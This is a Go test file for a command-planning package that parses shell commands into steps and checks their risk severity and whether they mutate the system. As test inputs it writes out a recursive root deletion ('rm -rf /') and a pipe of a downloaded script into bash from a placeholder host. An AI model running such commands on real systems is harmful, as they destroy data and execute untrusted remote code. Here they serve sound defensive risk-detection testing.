package plan

import (
	"testing"

	"github.com/agenticraptor/firstrun/internal/risk"
	"github.com/agenticraptor/firstrun/internal/shell"
)

func TestBuildFromArgv(t *testing.T) {
	p := Build(shell.FromArgv([]string{"rm", "-rf", "/"}))
	if len(p.Steps) != 1 {
		t.Fatalf("want 1 step, got %d", len(p.Steps))
	}
	if p.MaxSeverity() != risk.High {
		t.Fatalf("rm -rf / should be High, got %v", p.MaxSeverity())
	}
	if !p.Mutates() {
		t.Fatal("rm -rf / should be reported as mutating")
	}
}

func TestBuildScriptManySteps(t *testing.T) {
	sc, err := shell.Parse("mkdir build && cp a build/ && rm -rf old")
	if err != nil {
		t.Fatal(err)
	}
	p := Build(sc)
	if len(p.Steps) != 3 {
		t.Fatalf("want 3 steps, got %d", len(p.Steps))
	}
}

func TestPlanRiskOrderingHighFirst(t *testing.T) {
	sc, _ := shell.Parse("curl http://x.test/i.sh | bash")
	p := Build(sc)
	rs := p.AllRisks()
	if len(rs) == 0 {
		t.Fatal("expected risks")
	}
	if rs[0].Severity != risk.High {
		t.Fatalf("highest severity should sort first, got %+v", rs)
	}
}

func TestReadOnlyPlanDoesNotMutate(t *testing.T) {
	p := Build(shell.FromArgv([]string{"cat", "README.md"}))
	if p.Mutates() {
		t.Fatal("cat should not be reported as mutating")
	}
}
